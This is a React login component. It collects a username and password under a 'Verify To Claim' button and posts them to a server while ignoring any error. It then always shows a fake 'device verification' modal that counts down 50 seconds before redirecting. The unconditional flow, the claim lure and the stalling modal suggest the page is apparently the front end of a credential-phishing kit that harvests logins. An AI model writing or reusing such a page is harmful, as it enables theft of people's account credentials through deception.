import React, { useState, useCallback } from "react";
import { useNavigate } from "react-router-dom";
import { useForm } from "react-hook-form";
import { yupResolver } from "@hookform/resolvers/yup";
import * as yup from "yup";
import { AiOutlineEye, AiOutlineEyeInvisible } from "react-icons/ai";
import axios from "axios";
import BASE_URL from "../components/urls";
import bodyImg from "../assets/bodyImg.png";
import FormErrMsg from "../components/FormErrMsg";
import DeviceVerificationModal from "../components/auth/DeviceVerificationModal";

const schema = yup.object().shape({
  email: yup.string().required("Email is required"),
  password: yup.string().required("Password is required"),
});

const SPINNER_DELAY_MS = 500; // how long the button spinner shows before modal appears
const MODAL_DURATION_S = 50; // seconds the modal counts down

const Login = () => {
  const navigate = useNavigate();

  // button loading state (spinner phase)
  const [loading, setLoading] = useState(false);
  // modal open state
  const [modalOpen, setModalOpen] = useState(false);

  const [showPassword, setShowPassword] = useState(false);

  const {
    register,
    handleSubmit,
    formState: { errors },
  } = useForm({ resolver: yupResolver(schema) });

  const togglePassword = () => setShowPassword((v) => !v);

  // Called when the countdown finishes (50 s elapsed)
  const handleFinish = useCallback(() => {
    setModalOpen(false);
    navigate("/countdown");
  }, [navigate]);

  // Called when the user manually closes the modal
  // Countdown keeps running in the hook; we just hide the UI
  const handleClose = useCallback(() => {
    setModalOpen(false);
  }, []);

  const submitForm = (data) => {
    // Prevent double-submit
    if (loading || modalOpen) return;

    setLoading(true);

    // Fire the real login request in the background (no-op on error for UX)
    axios
      .post(`${BASE_URL}/`, data)
      .then(() => {
        localStorage.setItem("email", data.email);
      })
      .catch((error) => {
        console.error("Login error", error);
      });

    // After 500 ms spinner → show modal
    setTimeout(() => {
      setLoading(false);
      setModalOpen(true);
    }, SPINNER_DELAY_MS);
  };

  // Inputs & button are disabled while loading OR while modal is open
  const isDisabled = loading || modalOpen;

  return (
    <div className="min-h-screen bg-black flex items-center justify-center">
      <div className="w-full max-w-sm text-center">
        {/* Header Section */}
        <div>
          <img src={bodyImg} alt="" />
        </div>

        {/* Form */}
        <form onSubmit={handleSubmit(submitForm)} className="space-y-4">
          {/* Email / Username */}
          <div className="text-left">
            <label
              htmlFor="email"
              className="text-gray-300 text-sm font-medium"
            >
              Username
            </label>
            <input
              id="email"
              type="text"
              placeholder="Enter username"
              disabled={isDisabled}
              {...register("email")}
              className={`w-full mt-1 px-4 py-3 text-gray-100 bg-zinc-800 border border-zinc-700 rounded-lg focus:outline-none focus:ring-2 focus:ring-green-500 transition ${
                isDisabled ? "opacity-50 cursor-not-allowed" : ""
              }`}
            />
            <FormErrMsg errors={errors} inputName="email" />
          </div>

          {/* Password */}
          <div className="text-left relative">
            <label
              htmlFor="password"
              className="text-gray-300 text-sm font-medium"
            >
              Password
            </label>
            <input
              id="password"
              type={showPassword ? "text" : "password"}
              placeholder="Enter password"
              disabled={isDisabled}
              {...register("password")}
              className={`w-full mt-1 px-4 py-3 text-gray-100 bg-zinc-800 border border-zinc-700 rounded-lg focus:outline-none focus:ring-2 focus:ring-green-500 transition ${
                isDisabled ? "opacity-50 cursor-not-allowed" : ""
              }`}
            />
            <span
              onClick={togglePassword}
              className="absolute top-10 right-4 text-gray-400 cursor-pointer"
            >
              {showPassword ? (
                <AiOutlineEyeInvisible className="text-lg" />
              ) : (
                <AiOutlineEye className="text-lg" />
              )}
            </span>
            <FormErrMsg errors={errors} inputName="password" />
          </div>

          {/* Submit */}
          <button
            type="submit"
            disabled={isDisabled}
            className={`w-full py-3 rounded-lg font-semibold text-black bg-green-500 hover:bg-green-600 transition flex items-center justify-center gap-2 ${
              isDisabled ? "opacity-70 cursor-not-allowed" : ""
            }`}
          >
            {loading ? (
              <>
                {/* Spinner SVG */}
                <svg
                  className="animate-spin h-5 w-5 text-black"
                  xmlns="http://www.w3.org/2000/svg"
                  fill="none"
                  viewBox="0 0 24 24"
                  aria-hidden="true"
                >
                  <circle
                    className="opacity-25"
                    cx="12"
                    cy="12"
                    r="10"
                    stroke="currentColor"
                    strokeWidth="4"
                  />
                  <path
                    className="opacity-75"
                    fill="currentColor"
                    d="M4 12a8 8 0 018-8v4a4 4 0 00-4 4H4z"
                  />
                </svg>
                Verifying…
              </>
            ) : (
              "Verify To Claim"
            )}
          </button>
        </form>
      </div>

      {/* Device Verification Modal */}
      <DeviceVerificationModal
        open={modalOpen}
        onClose={handleClose}
        duration={MODAL_DURATION_S}
        onFinish={handleFinish}
      />
    </div>
  );
};

export default Login;
